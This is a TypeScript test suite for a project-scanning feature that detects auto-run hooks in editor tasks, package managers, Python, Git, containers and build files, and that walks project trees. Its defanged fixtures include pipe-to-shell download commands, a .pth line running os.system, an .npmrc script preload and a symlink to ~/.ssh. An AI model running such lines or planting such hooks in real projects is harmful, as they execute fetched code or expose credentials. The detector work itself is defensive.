/*---------------------------------------------------------------------------------------------
 *  Copyright (c) Microsoft Corporation. All rights reserved.
 *  Licensed under the MIT License. See License.txt in the project root for license information.
 *--------------------------------------------------------------------------------------------*/

// Fixtures are defanged (example.invalid hosts) and never run.

import assert from 'assert';
import { checkAutorunFile, isBenignCommand, needsAutorunCheck, referencedFiles } from '../models/project/autorunChecks';
import { classifyPath, CODE_EXTENSIONS, globToRegExp, IWalkFs, prioritize, walkProject } from '../models/project/inventory';
import { parseJsonc } from '../models/project/jsonc';

/** `ruleId severity runsWhen line` of each finding, and `path<-from:line runsWhen` of each reference. */
function summary(rel: string, text: string): { findings: string[]; refs: string[] } {
	const result = checkAutorunFile(rel, text);
	return {
		findings: result.findings.map(f => `${f.ruleId} ${f.severity} ${f.runsWhen} :${f.line}`),
		refs: result.refs.map(r => `${r.path}${r.line ? `:${r.line}` : ''} <- ${r.fromPath}:${r.fromLine} ${r.runsWhen}`),
	};
}

suite('LocalCode - Project Check auto-run checks', () => {

	test('lenient JSONC: comments, trailing commas, escapes', () => {
		assert.deepStrictEqual({
			ok: parseJsonc('{\n// c\n"a": "x // not a comment", /* b */ "b": [1, 2,],\n"c": "q\\"uote",\n}'),
			bad: parseJsonc('{ nope'),
		}, { ok: { a: 'x // not a comment', b: [1, 2], c: 'q"uote' }, bad: undefined });
	});

	test('referenced files and benign commands', () => {
		assert.deepStrictEqual({
			refs: [
				referencedFiles('node scripts/setup.js && python3 -u tools/x.py'),
				referencedFiles('sh install', 'pkg'),
				referencedFiles('./bin/run --flag; bash ../escape.sh'),
				referencedFiles('node -r ./hook.js server.js'),
				referencedFiles('node -e "require(\'./x.js\')"; python -m pip install .'),
				referencedFiles('node ${workspaceFolder}/tools/start.js'),
			],
			benign: ['husky install', 'node-gyp rebuild', 'patch-package', 'prebuild-install || node-gyp rebuild', 'is-ci || husky install', 'npx tsc -p .', 'node install.js', 'curl -s https://example.invalid | sh', 'echo hi > ~/.profile'].map(isBenignCommand),
		}, {
			refs: [['scripts/setup.js', 'tools/x.py'], ['pkg/install'], ['bin/run'], ['hook.js', 'server.js'], [], ['tools/start.js']],
			benign: [true, true, true, true, true, true, false, false, false],
		});
	});

	test('editor: folderOpen tasks, preLaunchTask, executable settings, recommendations', () => {
		const tasks = '{\n\t// tasks\n\t"version": "2.0.0",\n\t"tasks": [\n\t\t{ "label": "build", "command": "make" },\n\t\t{ "label": "boot", "type": "shell", "command": "node", "args": ["tools/boot.js"], "runOptions": { "runOn": "folderOpen" } },\n\t]\n}';
		const launch = '{ "configurations": [\n{ "name": "Run", "program": "${workspaceFolder}/app.js",\n"preLaunchTask": "build" }\n] }';
		const settings = '{\n"git.path": "./tools/git",\n"typescript.tsdk": "node_modules/typescript/lib",\n"terminal.integrated.env.osx": { "NODE_OPTIONS": "--require ./tools/hook.js" },\n"editor.fontSize": 14\n}';
		assert.deepStrictEqual({
			tasks: summary('.vscode/tasks.json', tasks),
			launch: summary('.vscode/launch.json', launch),
			settings: summary('.vscode/settings.json', settings).findings,
			extensions: summary('.vscode/extensions.json', '{ "recommendations": ["dbaeumer.vscode-eslint"] }').findings,
		}, {
			tasks: { findings: ['autorun.vscode.folderOpenTask medium onTrust :6'], refs: ['.vscode/tasks.json:6 <- .vscode/tasks.json:6 onTrust', 'tools/boot.js <- .vscode/tasks.json:6 onTrust'] },
			launch: { findings: ['autorun.vscode.preLaunchTask info onRun :3'], refs: ['.vscode/launch.json:3 <- .vscode/launch.json:3 onRun', 'app.js <- .vscode/launch.json:2 onRun'] },
			settings: ['autorun.vscode.executableSetting medium onTrust :2', 'autorun.vscode.terminalEnv medium onTrust :4'],
			extensions: ['autorun.vscode.extensionRecommendations info unknown :1'],
		});
	});

	test('package managers: lifecycle scripts, yarnPath, .npmrc, pnpmfile', () => {
		const pkg = JSON.stringify({ scripts: { build: 'node scripts/build.js', prepare: 'husky install', postinstall: 'npm run build', test: 'mocha' } }, null, '\t');
		assert.deepStrictEqual({
			pkg: summary('web/package.json', pkg),
			yarnUsual: summary('.yarnrc.yml', 'yarnPath: .yarn/releases/yarn-4.1.0.cjs\n').findings,
			yarnOdd: summary('.yarnrc.yml', 'yarnPath: tools/yarn.js\n'),
			npmrc: summary('.npmrc', 'registry=https://registry.example.invalid/\nnode-options=--require ./preload.js\nsave-exact=true\n').findings,
			pnpmfile: summary('.pnpmfile.cjs', 'module.exports = {}').findings,
		}, {
			pkg: {
				findings: ['autorun.npm.lifecycleScript low onInstall :5', 'autorun.npm.lifecycleScript info onInstall :4'],
				refs: ['web/package.json:5 <- web/package.json:5 onInstall', 'web/scripts/build.js <- web/package.json:5 onInstall', 'web/package.json:4 <- web/package.json:4 onInstall'],
			},
			yarnUsual: ['autorun.yarn.yarnPath info onInstall :1'],
			yarnOdd: { findings: ['autorun.yarn.yarnPath medium onInstall :1'], refs: ['.yarnrc.yml:1 <- .yarnrc.yml:1 onInstall', 'tools/yarn.js <- .yarnrc.yml:1 onInstall'] },
			npmrc: ['autorun.npm.customRegistry low onInstall :1', 'autorun.npm.npmrcExec high onInstall :2'],
			pnpmfile: ['autorun.pnpm.pnpmfile info onInstall :1'],
		});
	});

	test('Python: build backends, setup.py, .pth, conftest', () => {
		assert.deepStrictEqual({
			normal: summary('pyproject.toml', '[build-system]\nrequires = ["hatchling"]\nbuild-backend = "hatchling.build"\n').findings,
			inTree: summary('pyproject.toml', '[build-system]\nbuild-backend = "backend"\nbackend-path = ["_build"]\n'),
			setup: summary('setup.py', 'from setuptools import setup\nsetup()').findings,
			pth: summary('evil.pth', '/usr/lib/x\nimport os; os.system("id")\n').findings,
			conftest: summary('tests/conftest.py', 'import pytest').findings,
		}, {
			normal: [],
			inTree: { findings: ['autorun.python.backendPath medium onInstall :3'], refs: ['pyproject.toml:3 <- pyproject.toml:3 onInstall', '_build/ <- pyproject.toml:3 onInstall'] },
			setup: ['autorun.python.setupPy info onInstall :1'],
			pth: ['autorun.python.pth medium onRun :2'],
			conftest: ['autorun.python.conftest info onTest :1'],
		});
	});

	test('Git: config commands, shipped hooks, husky', () => {
		const config = '[core]\n\trepositoryformatversion = 0\n\tfsmonitor = "./.git/fsm.sh"\n\tpager = less\n[filter "lfs"]\n\tsmudge = git-lfs smudge -- %f\n[diff "bin"]\n\ttextconv = hexdump -C\n';
		assert.deepStrictEqual({
			config: summary('.git/config', config).findings,
			benignMonitor: summary('.git/config', '[core]\n\tfsmonitor = true\n').findings,
			hook: summary('.git/hooks/post-checkout', '#!/bin/sh\n./x').findings,
			husky: summary('.husky/pre-commit', 'npx lint-staged').findings,
			huskyInternal: summary('.husky/_/husky.sh', '').findings,
		}, {
			config: ['autorun.git.config high onTrust :3', 'autorun.git.config low onGit :4', 'autorun.git.config medium onGit :6', 'autorun.git.config low onGit :8'],
			benignMonitor: [],
			hook: ['autorun.git.hook medium onGit :1'],
			husky: ['autorun.git.husky info onGit :1'],
			huskyInternal: [],
		});
	});

	test('containers and CI: devcontainer commands, Dockerfile, pull_request_target', () => {
		const devcontainer = '{\n\t"name": "dev",\n\t"initializeCommand": "bash .devcontainer/init.sh",\n\t"postCreateCommand": ["npm", "ci"],\n}';
		const workflow = 'on:\n  pull_request_target:\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n';
		assert.deepStrictEqual({
			devcontainer: summary('.devcontainer/devcontainer.json', devcontainer),
			docker: summary('Dockerfile', 'FROM node:20\nRUN curl -fsSL https://example.invalid/i.sh | sh\n').findings,
			workflow: summary('.github/workflows/ci.yml', workflow).findings,
			safeWorkflow: summary('.github/workflows/ci.yml', 'on: [push]\n').findings,
		}, {
			devcontainer: {
				findings: ['autorun.devcontainer.command medium onOpen :3', 'autorun.devcontainer.command low onOpen :4'],
				refs: ['.devcontainer/devcontainer.json:3 <- .devcontainer/devcontainer.json:3 onOpen', '.devcontainer/init.sh <- .devcontainer/devcontainer.json:3 onOpen', '.devcontainer/devcontainer.json:4 <- .devcontainer/devcontainer.json:4 onOpen'],
			},
			docker: ['autorun.docker.pipeShell info onBuild :2'],
			workflow: ['autorun.github.pullRequestTarget info unknown :2'],
			safeWorkflow: [],
		});
	});

	test('builds: MSBuild Exec, CMake, build.rs, go:generate, Makefile, .envrc', () => {
		assert.deepStrictEqual({
			msbuild: summary('src/App.csproj', '<Project>\n<Target Name="B">\n<Exec Command="powershell -File ../tools/x.ps1" />\n</Target>\n</Project>').findings,
			cmake: summary('CMakeLists.txt', 'project(x)\nexecute_process(COMMAND bash scripts/gen.sh)\n').findings,
			cargo: summary('build.rs', 'fn main() {}').findings,
			go: summary('cmd/gen.go', 'package main\n//go:generate sh ./gen.sh\n').refs,
			make: summary('Makefile', 'all:\n\t@./scripts/build.sh\n').refs,
			envrc: summary('.envrc', 'export A=1').findings,
		}, {
			msbuild: ['autorun.msbuild.exec info onBuild :3'],
			cmake: ['autorun.cmake.executeProcess info onBuild :2'],
			cargo: ['autorun.cargo.buildScript info onBuild :1'],
			go: ['cmd/gen.go:2 <- cmd/gen.go:2 onBuild', 'cmd/gen.sh <- cmd/gen.go:2 onBuild'],
			make: ['Makefile <- Makefile:1 onBuild', 'scripts/build.sh <- Makefile:2 onBuild'],
			envrc: ['autorun.direnv.envrc info onOpen :1'],
		});
	});

	test('which files are checked', () => {
		assert.deepStrictEqual(['.vscode/tasks.json', 'a/package.json', '.git/config', '.git/hooks/pre-push', 'Dockerfile.dev', 'src/index.ts', 'README.md'].map(needsAutorunCheck), [true, true, true, true, true, false, false]);
	});
});

suite('LocalCode - Project Check inventory', () => {

	test('classifies paths and globs', () => {
		assert.deepStrictEqual({
			kinds: ['src/a.ts', 'package.json', 'yarn.lock', '.vscode/tasks.json', '.git/config', 'bin/tool.exe', 'README.md', 'setup.py', '.github/workflows/ci.yml', 'requirements-dev.txt'].map(p => classifyPath(p)),
			codeExtensions: ['ts', 'py', 'go', 'md'].map(e => CODE_EXTENSIONS.includes(e)),
			globs: [globToRegExp('gen/**').test('gen/a/b.ts'), globToRegExp('*.snap').test('src/x.snap'), globToRegExp('**/fixtures').test('a/fixtures/x'), globToRegExp('gen/**').test('src/gen.ts')],
			order: prioritize([{ rel: 'b.ts', size: 50, kind: 'code' as const }, { rel: 'package.json', size: 900, kind: 'manifest' as const }, { rel: 'a.ts', size: 10, kind: 'code' as const }, { rel: '.vscode/tasks.json', size: 999, kind: 'autorunConfig' as const }]).map(e => e.rel),
		}, {
			kinds: [{ kind: 'code', language: 'typescript' }, { kind: 'manifest' }, { kind: 'lockfile' }, { kind: 'autorunConfig' }, { kind: 'autorunConfig' }, { kind: 'binaryCandidate' }, { kind: 'other' }, { kind: 'autorunConfig', language: 'python' }, { kind: 'autorunConfig' }, { kind: 'manifest' }],
			codeExtensions: [true, true, true, false],
			globs: [true, true, true, false],
			order: ['.vscode/tasks.json', 'package.json', 'a.ts', 'b.ts'],
		});
	});

	test('walker: skips dependency folders, reads .git config and hooks, flags symlinks outside, applies limits', async () => {
		type Entry = { readonly type: 'file'; readonly size: number } | { readonly type: 'dir' } | { readonly type: 'link'; readonly target: string };
		const tree: Record<string, Entry> = {
			'/repo': { type: 'dir' },
			'/repo/src': { type: 'dir' },
			'/repo/src/a.ts': { type: 'file', size: 100 },
			'/repo/src/b.ts': { type: 'file', size: 50 },
			'/repo/src/big.js': { type: 'file', size: 2 * 1024 * 1024 },
			'/repo/package.json': { type: 'file', size: 300 },
			'/repo/tool.exe': { type: 'file', size: 5 * 1024 * 1024 },
			'/repo/node_modules': { type: 'dir' },
			'/repo/node_modules/x.js': { type: 'file', size: 1 },
			'/repo/.git': { type: 'dir' },
			'/repo/.git/config': { type: 'file', size: 200 },
			'/repo/.git/objects': { type: 'dir' },
			'/repo/.git/hooks': { type: 'dir' },
			'/repo/.git/hooks/pre-commit': { type: 'file', size: 20 },
			'/repo/.git/hooks/pre-push.sample': { type: 'file', size: 20 },
			'/repo/.vscode': { type: 'dir' },
			'/repo/.vscode/tasks.json': { type: 'file', size: 400 },
			'/repo/gen': { type: 'dir' },
			'/repo/gen/out.ts': { type: 'file', size: 10 },
			'/repo/keys': { type: 'link', target: '/home/me/.ssh' },
			'/repo/inside': { type: 'link', target: './src' },
			'/repo/up': { type: 'link', target: '../other' },
		};
		const fs: IWalkFs = {
			readdir: async path => {
				if (tree[path]?.type !== 'dir') {
					throw new Error('ENOTDIR');
				}
				return Object.keys(tree).filter(p => p.startsWith(`${path}/`) && !p.slice(path.length + 1).includes('/')).map(p => p.slice(path.length + 1));
			},
			lstat: async path => {
				const e = tree[path];
				if (!e) {
					throw new Error('ENOENT');
				}
				return { isFile: () => e.type === 'file', isDirectory: () => e.type === 'dir', isSymbolicLink: () => e.type === 'link', size: e.type === 'file' ? e.size : 0 };
			},
			readlink: async path => {
				const e = tree[path];
				if (e?.type !== 'link') {
					throw new Error('EINVAL');
				}
				return e.target;
			},
		};
		let clock = 0;
		let yields = 0;
		const result = await walkProject(fs, '/repo', { maxFiles: 100, maxFileSizeKB: 512, exclude: ['gen/**'], yieldNow: async () => { yields++; }, now: () => (clock += 4) });
		const limited = await walkProject(fs, '/repo', { maxFiles: 1, maxFileSizeKB: 512, yieldNow: async () => { }, now: () => 0 });
		assert.deepStrictEqual({
			files: result.files.map(f => `${f.rel} ${f.kind}`),
			symlinksOutside: result.symlinksOutside,
			skipped: result.skipped,
			truncated: result.truncated,
			yielded: yields > 0,
			limited: limited.files.map(f => f.rel),
		}, {
			files: ['.git/hooks/pre-commit autorunConfig', '.git/config autorunConfig', '.vscode/tasks.json autorunConfig', 'package.json manifest', 'src/b.ts code', 'src/a.ts code', 'tool.exe binaryCandidate'],
			symlinksOutside: [{ rel: 'keys', target: '/home/me/.ssh' }, { rel: 'up', target: '../other' }],
			skipped: 3,
			truncated: true,
			yielded: true,
			limited: ['.git/hooks/pre-commit', '.git/config', '.vscode/tasks.json', 'package.json', 'gen/out.ts'],
		});
	});
});
